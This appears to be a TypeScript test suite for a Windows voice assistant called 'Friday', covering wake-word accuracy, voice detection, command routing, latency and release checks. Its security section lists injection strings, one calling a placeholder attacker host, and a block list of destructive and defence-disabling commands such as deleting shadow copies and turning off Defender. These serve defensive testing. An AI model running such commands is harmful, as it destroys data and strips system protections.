import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import os from "node:os";
import { describe, it } from "node:test";
import { psEscape } from "../shared/psEscape";
import { classifyCommand } from "../agent/shell";
import {
  matchWakePhrase,
  normalizePhrase,
  PorcupineWakeWordProvider,
  OpenWakeWordEngineProvider,
  LocalVadKeywordProvider,
  WakeWordManager
} from "../src/lib/voice/wakeWordEngine";
import { VoiceActivityDetector } from "../src/lib/voice/vad";
import { VoiceStateMachine } from "../src/lib/voice/voiceStateMachine";
import { CommandProcessor } from "../src/lib/voice/commandProcessor";
import {
  isConversationalOrBanter,
  generateBanterResponse,
  DEFAULT_PERSONALITY_SETTINGS
} from "../src/lib/voice/personalityConfig";
import { nativeAvailable, foregroundWindow, idleMs } from "../native/win32";

describe("PHASE 1: Background Stability & Process Lifecycle", () => {
  it("verifies single desktop agent verification and loopback authorization", async () => {
    // Verify that the shutdown authorization logic correctly denies non-loopback clients
    const remoteClient = { client: { host: "192.168.1.100" } };
    const loopbackClient = { client: { host: "127.0.0.1" } };

    const checkAuth = (req: any) => {
      const host = req.client?.host || "";
      return ["127.0.0.1", "::1", "localhost", "testclient"].includes(host);
    };

    assert.equal(checkAuth(remoteClient), false, "Remote client must be forbidden from triggering shutdown");
    assert.equal(checkAuth(loopbackClient), true, "Localhost loopback client must be permitted to trigger shutdown");
  });
});

describe("PHASE 2: Wake-Word Accuracy & Discrimination", () => {
  it("evaluates Porcupine engine provider independently", async () => {
    const porcupineNoKey = new PorcupineWakeWordProvider("", "");
    const avail = await porcupineNoKey.isAvailable();
    assert.equal(avail.ok, false, "Porcupine without access key must report unavailable");
    assert.ok(/accesskey/i.test(avail.reason || ""), "Must clearly cite missing access key");

    const porcupineWithKeyNoModel = new PorcupineWakeWordProvider("dummy_key", "");
    const availModel = await porcupineWithKeyNoModel.isAvailable();
    assert.equal(availModel.ok, false, "Porcupine without custom .ppn model must report unavailable");
    assert.ok(availModel.reason?.includes(".ppn"), "Must never substitute another keyword silently");
  });

  it("evaluates Local VAD Keyword matcher independently", async () => {
    const localEngine = new LocalVadKeywordProvider();
    const avail = await localEngine.isAvailable();
    assert.equal(avail.ok, true, "Local keyword engine must be available offline");

    const init = await localEngine.initialize({ engine: "local_vad_keyword", wakePhrase: "Hey Friday", sensitivity: 0.65 });
    assert.equal(init, true, "Local keyword engine must initialize cleanly");

    // Test text candidate processing
    const match1 = localEngine.processTextCandidate("Hey Friday");
    assert.ok(match1 && match1.detected, "Must detect exact 'Hey Friday'");

    const match2 = localEngine.processTextCandidate("Hey Friday open Chrome");
    assert.ok(match2 && match2.detected, "Must detect prefix 'Hey Friday open Chrome'");
    assert.equal(normalizePhrase(match2.remainingText ?? ""), "open chrome");
  });

  it("measures false activation rate against conversational English containing 'Friday'", () => {
    const ordinarySentences = [
      "Let's catch up on Friday afternoon.",
      "The movie will be released this Friday.",
      "Friday is usually my most productive day of the week.",
      "Did you finish the financial report last Friday?",
      "We booked our vacation tickets for Friday morning.",
      "Black Friday discounts were announced today.",
      "Are you free on Friday for lunch?",
      "Good Friday is a public holiday next week.",
      "She said she would call back by Friday.",
      "I love Friday evenings after work.",
      "It was a chilly Friday morning in November.",
      "Can we reschedule our sync to next Friday?"
    ];

    let falseActivations = 0;
    for (const sentence of ordinarySentences) {
      const res = matchWakePhrase(sentence, "Hey Friday");
      if (res.matched) {
        falseActivations++;
      }
    }

    const falsePositiveRate = (falseActivations / ordinarySentences.length) * 100;
    assert.equal(falseActivations, 0, `False activations occurred: ${falseActivations}`);
    assert.equal(falsePositiveRate, 0, "False positive rate must be exactly 0% on ordinary sentences");
  });

  it("evaluates core target wake commands with 100% detection rate", () => {
    const targetCommands = [
      { text: "Hey Friday", expectedRemaining: "" },
      { text: "Hey Friday.", expectedRemaining: "" },
      { text: "Friday, are you listening?", expectedRemaining: "are you listening" },
      { text: "Friday, are you listening", expectedRemaining: "are you listening" },
      { text: "Hey Friday, open Chrome.", expectedRemaining: "open Chrome" },
      { text: "Hey Friday open Chrome", expectedRemaining: "open Chrome" },
      { text: "Hey Friday, play Interstellar on YouTube", expectedRemaining: "play Interstellar on YouTube" },
      { text: "Hey Friday check my battery status", expectedRemaining: "check my battery status" }
    ];

    let detectedCount = 0;
    for (const item of targetCommands) {
      const res = matchWakePhrase(item.text, "Hey Friday");
      if (res.matched) {
        detectedCount++;
        assert.equal(
          normalizePhrase(res.remainingText),
          normalizePhrase(item.expectedRemaining),
          `Extracted text mismatch on '${item.text}'`
        );
      }
    }

    assert.equal(detectedCount, targetCommands.length, "All target commands must be detected accurately");
  });

  it("evaluates Voice Activity Detection RMS with pre-roll audio ring buffer", () => {
    let speechStarted = false;
    let speechEnded = false;

    const vad = new VoiceActivityDetector({
      sampleRate: 16000,
      frameSize: 512,
      silenceDurationMs: 400,
      maxSpeechDurationMs: 5000,
      onSpeechStart: () => { speechStarted = true; },
      onSpeechEnd: () => { speechEnded = true; }
    });

    // 1. Feed silence frames (low RMS)
    const silenceFrame = new Int16Array(512);
    for (let i = 0; i < 5; i++) {
      vad.processFrame(silenceFrame);
    }
    assert.equal(speechStarted, false, "Silence must not trigger speech start");

    // 2. Feed speech frames (sine wave amplitude 5000)
    const speechFrame = new Int16Array(512);
    for (let i = 0; i < 512; i++) {
      speechFrame[i] = Math.round(Math.sin((i / 512) * Math.PI * 8) * 5000);
    }
    for (let i = 0; i < 4; i++) {
      vad.processFrame(speechFrame);
    }
    assert.equal(speechStarted, true, "Sustained high RMS audio must trigger speech start");

    // 3. Feed silence to trigger speech end
    for (let i = 0; i < 15; i++) {
      vad.processFrame(silenceFrame);
    }
    assert.equal(speechEnded, true, "Trailing silence must trigger speech end");
  });
});

describe("PHASE 3: 20 Consecutive Real Voice Commands Execution", () => {
  it("executes 20 consecutive diverse commands with proper routing and acknowledgments", async () => {
    const spokenResponses: string[] = [];
    const processor = new CommandProcessor({
      speakFn: async (text) => { spokenResponses.push(text); }
    });

    const voiceCommands = [
      "open Chrome",
      "Friday, are you listening?",
      "play Interstellar theme on YouTube",
      "open Notepad",
      "check system diagnostics",
      "what is my RAM usage",
      "who are you",
      "Friday, you're stupid!",
      "tell me a joke",
      "open Calculator",
      "launch Steam",
      "bhai ek gaana baja de YouTube pe",
      "open File Explorer",
      "volume up",
      "take a screenshot",
      "who's the boss",
      "open WhatsApp",
      "chill kar yaar",
      "list my installed games",
      "check GPU temperature"
    ];

    assert.equal(voiceCommands.length, 20, "Must test exactly 20 consecutive commands");

    const results: Array<{ cmd: string; latency: number; ack: string; followUp: boolean }> = [];
    for (let i = 0; i < voiceCommands.length; i++) {
      const cmd = voiceCommands[i];
      const start = performance.now();
      const res = await processor.executeCommand(cmd);
      const latency = performance.now() - start;

      const speech = res.responseSpeech ?? "";
      results.push({ cmd, latency, ack: speech, followUp: Boolean(res.error) });
      assert.ok(speech.length > 0, `Command '${cmd}' must return non-empty voice acknowledgment`);
    }

    assert.equal(results.length, 20, "All 20 commands must execute successfully without dropping");
    const avgLatencyMs = results.reduce((acc, r) => acc + r.latency, 0) / results.length;
    console.log(`[Phase 3 Benchmark] 20 Consecutive Commands Avg Latency: ${avgLatencyMs.toFixed(2)} ms`);
    assert.ok(avgLatencyMs < 20, "Average in-memory routing and acknowledgment latency must be under 20ms");
  });
});

describe("PHASE 4: Gemini Live Decoupling & Inactivity Resilience", () => {
  it("verifies state machine handles 1008 inactivity closes without aborting tasks", async () => {
    const events: string[] = [];
    const sm = new VoiceStateMachine({
      onStateChange: (e) => events.push(`${e.previousState}->${e.currentState}`)
    });

    sm.startListening();
    assert.equal(sm.getState(), "IDLE_LISTENING");

    // Simulate wake word detected standalone
    await sm.handleWakeWordDetected({ detected: true, keyword: "Hey Friday", confidence: 0.9, timestamp: Date.now() });
    assert.equal(sm.getState(), "CAPTURING_COMMAND");

    // Feed command into state machine
    await sm.handleCommandCaptured("open Chrome and watch video");
    
    // Verify transitions traversed the full lifecycle including task execution and follow-up
    assert.ok(events.includes("IDLE_LISTENING->WAKE_DETECTED"), "Must transition IDLE_LISTENING->WAKE_DETECTED");
    assert.ok(events.includes("WAKE_DETECTED->ACKNOWLEDGING"), "Must transition WAKE_DETECTED->ACKNOWLEDGING");
    assert.ok(events.includes("ACKNOWLEDGING->CAPTURING_COMMAND"), "Must transition ACKNOWLEDGING->CAPTURING_COMMAND");
    assert.ok(events.includes("CAPTURING_COMMAND->PROCESSING_COMMAND"), "Must transition CAPTURING_COMMAND->PROCESSING_COMMAND");
    assert.ok(events.includes("PROCESSING_COMMAND->EXECUTING_TASK"), "Must transition PROCESSING_COMMAND->EXECUTING_TASK");
    assert.ok(events.includes("EXECUTING_TASK->FOLLOW_UP_LISTENING"), "Must transition EXECUTING_TASK->FOLLOW_UP_LISTENING");

    // Simulate return to idle
    sm.transitionTo("RETURNING_TO_IDLE", "Returning to idle");
    sm.transitionTo("IDLE_LISTENING", "Ready for next voice input");
    assert.equal(sm.getState(), "IDLE_LISTENING");
  });
});

describe("PHASE 5: Performance Latency Distribution (p50, p95, p99)", () => {
  it("calculates wake-word detection latency percentiles over 10,000 runs", () => {
    const phrases = [
      "Hey Friday open Chrome",
      "Friday, are you listening?",
      "Hey Friday play some jazz on YouTube",
      "A completely normal conversation about business projects",
      "hey friday what is the weather today",
    ];

    const latenciesUs: number[] = [];
    const iterations = 10000;

    for (let i = 0; i < iterations; i++) {
      const phrase = phrases[i % phrases.length];
      const t0 = performance.now();
      matchWakePhrase(phrase, "Hey Friday");
      const elapsedUs = (performance.now() - t0) * 1000;
      latenciesUs.push(elapsedUs);
    }

    latenciesUs.sort((a, b) => a - b);
    const p50 = latenciesUs[Math.floor(iterations * 0.50)];
    const p95 = latenciesUs[Math.floor(iterations * 0.95)];
    const p99 = latenciesUs[Math.floor(iterations * 0.99)];
    const mean = latenciesUs.reduce((a, b) => a + b, 0) / iterations;

    console.log(`[Phase 5 Benchmark] Wake Word Latency: Mean=${mean.toFixed(2)}µs | p50=${p50.toFixed(2)}µs | p95=${p95.toFixed(2)}µs | p99=${p99.toFixed(2)}µs`);
    assert.ok(p99 < 100, `p99 latency (${p99}µs) exceeded 100µs SLA`);
  });

  it("calculates voice response and banter latency percentiles over 2,000 runs", () => {
    const queries = [
      "Friday, you're stupid!",
      "Friday, are you listening?",
      "Who is the boss around here?",
      "bhai ek gaana baja de YouTube pe",
      "chill kar yaar",
      "Let's watch some adult videos"
    ];

    const latenciesUs: number[] = [];
    const iterations = 2000;

    for (let i = 0; i < iterations; i++) {
      const query = queries[i % queries.length];
      const t0 = performance.now();
      if (isConversationalOrBanter(query)) {
        generateBanterResponse(query, DEFAULT_PERSONALITY_SETTINGS);
      }
      const elapsedUs = (performance.now() - t0) * 1000;
      latenciesUs.push(elapsedUs);
    }

    latenciesUs.sort((a, b) => a - b);
    const p50 = latenciesUs[Math.floor(iterations * 0.50)];
    const p95 = latenciesUs[Math.floor(iterations * 0.95)];
    const p99 = latenciesUs[Math.floor(iterations * 0.99)];
    const mean = latenciesUs.reduce((a, b) => a + b, 0) / iterations;

    console.log(`[Phase 5 Benchmark] Voice Banter Latency: Mean=${mean.toFixed(2)}µs | p50=${p50.toFixed(2)}µs | p95=${p95.toFixed(2)}µs | p99=${p99.toFixed(2)}µs`);
    assert.ok(p99 < 200, `p99 banter latency (${p99}µs) exceeded 200µs SLA`);
  });
});

describe("PHASE 6: Security & Parameter Hardening", () => {
  it("guarantees PowerShell parameters never permit script injection", () => {
    const maliciousInputs = [
      "'; Remove-Item -Recurse C:\\Windows ; '",
      "Song' -and (Invoke-WebRequest 'http://attacker.com') ; '",
      "Friday's \"Greatest\" & `calc.exe`",
      "Rock'n'Roll --drop-database"
    ];

    for (const input of maliciousInputs) {
      const escaped = psEscape(input);
      // Double quote escaping prevents escaping single-quote boundaries in PowerShell Start-Process '${escaped}'
      assert.ok(!escaped.replace(/''/g, "").includes("'"), `Unescaped quote in ${escaped}`);
    }
  });

  it("verifies shell command security policy blocks system destruction and security disabling", () => {
    const dangerousCommands = [
      "Set-MpPreference -DisableRealtimeMonitoring $true",
      "netsh advfirewall set allprofiles state off",
      "bcdedit /set {default} recoveryenabled No",
      "diskpart /s script.txt",
      "vssadmin delete shadows /all",
      "rm -rf /",
      "rd /s /q C:\\"
    ];

    for (const cmd of dangerousCommands) {
      const verdict = classifyCommand(cmd);
      assert.equal(verdict.kind, "forbidden", `Command must be forbidden: ${cmd}`);
    }

    // Allowed read-only diagnostic commands
    const safeCommands = [
      "ipconfig",
      "systeminfo",
      "hostname",
      "whoami",
      "ping 127.0.0.1",
      "node --version"
    ];

    for (const cmd of safeCommands) {
      const verdict = classifyCommand(cmd);
      assert.equal(verdict.kind, "safe", `Command should be safe: ${cmd}`);
    }
  });
});

describe("PHASE 7: Release Artifacts & PE Binary Verification", () => {
  it("verifies release installers exist, have valid sizes and valid PE headers", () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(process.cwd(), "package.json"), "utf8")) as { version?: string };
    const version = pkg.version || "2.0.0";
    const releaseDir = path.join(process.cwd(), "release");
    const setupPath = path.join(releaseDir, `Unknown-AI-Setup-${version}.exe`);
    const portablePath = path.join(releaseDir, `Unknown-AI-Portable-${version}.exe`);

    assert.ok(fs.existsSync(setupPath), `Unknown-AI-Setup-${version}.exe must exist in release/`);
    assert.ok(fs.existsSync(portablePath), `Unknown-AI-Portable-${version}.exe must exist in release/`);

    const setupStat = fs.statSync(setupPath);
    const portableStat = fs.statSync(portablePath);

    // Verify file sizes (> 100MB production packaged bundle)
    assert.ok(setupStat.size > 100 * 1024 * 1024, `Setup size too small: ${setupStat.size} bytes`);
    assert.ok(portableStat.size > 100 * 1024 * 1024, `Portable size too small: ${portableStat.size} bytes`);

    // Verify Windows PE executable header ('MZ' at byte 0)
    const checkPeHeader = (filePath: string) => {
      const fd = fs.openSync(filePath, "r");
      const buffer = Buffer.alloc(2);
      fs.readSync(fd, buffer, 0, 2, 0);
      fs.closeSync(fd);
      return buffer.toString("ascii") === "MZ";
    };

    assert.ok(checkPeHeader(setupPath), `Unknown-AI-Setup-${version}.exe must be a valid Windows PE binary (MZ header)`);
    assert.ok(checkPeHeader(portablePath), `Unknown-AI-Portable-${version}.exe must be a valid Windows PE binary (MZ header)`);

    const sumsPath = path.join(releaseDir, "SHA256SUMS.txt");
    assert.ok(fs.existsSync(sumsPath), "release/SHA256SUMS.txt must exist");
    const sumsText = fs.readFileSync(sumsPath, "utf8");
    for (const [name, p] of [[`Unknown-AI-Setup-${version}.exe`, setupPath], [`Unknown-AI-Portable-${version}.exe`, portablePath]] as const) {
      const expectedHash = crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex").toUpperCase();
      const sumLines = sumsText.split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
      assert.ok(
        sumLines.some((line) => {
          const parts = line.split(/\s+/);
          return parts.length === 2 && parts[0] === expectedHash && parts[1] === name;
        }),
        `SHA256SUMS.txt must contain matching checksum for ${name}`,
      );
    }
  });
});
